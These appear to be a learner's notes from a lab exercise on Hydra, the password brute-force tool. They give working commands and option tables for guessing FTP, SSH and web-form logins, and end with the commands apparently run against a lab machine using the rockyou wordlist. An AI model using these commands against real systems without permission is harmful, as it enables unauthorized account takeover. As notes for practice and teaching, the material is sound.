	brute force online password cracking program

##### Commands
	e.g. FTP username =user passwordlist = passlist.txt
	hydra -l user -P passlist.txt ftp://Machine_IP

###### SSH
	hydra -l <username> -P <full path to pass> MACHINE_IP -t 4 ssh

| Option | Description                            |
| ------ | -------------------------------------- |
| -l     | specifies the (SSH) username for login |
| -P     | indicates a list of passwords          |
| -t     | sets the number of threads to spawn    |
###### Post Web Form
	hydra can be used to brute force web forms
	must know which type of request to make (commonly GET or POST)
	e.g.
		sudo hydra <username> <wordlist> MACHINE_IP http-post-form
		"<path>:<login_credentials>:<invalid_response>"

| Option              | Description                                                                    |
| ------------------- | ------------------------------------------------------------------------------ |
| http-post-form      | type of the Form is POST                                                       |
| <'path'>            | login page URL example login.php                                               |
| <login_credentials> | username and password used to login example<br>username=^USER^&password=^PASS^ |
| <invalid_response>  | part of the response when login fails                                          |
| -V                  | verbose output for every attempt                                               |
more concret example :`hydra -l <username> -P <wordlist> 10.112.152.62 http-post-form "/:username=^USER^&password=^PASS^:F=incorrect" -V`
login page is only /
F=incorrect is a string that appears in the server reply when the login fails

side note:
specify port number using -s<'port'> e.g.:
`hydra -l <username> -P <wordlist> 10.112.152.62 http-post-form "/:username=^USER^&password=^PASS^:F=incorrect" -s <port> -V`

make sure username&password request matches
invalid_response can be a string on the site or in the url

commands used:
hydra -l molly -P /usr/share/wordlists/rockyou.txt 10.112.152.62 http-post-form "/:username=^USER^&password=^PASS^:Your username or password is incorrect."

hydra -l molly -P /usr/share/wordlists/rockyou.txt 10.112.152.62 -t 4 ssh

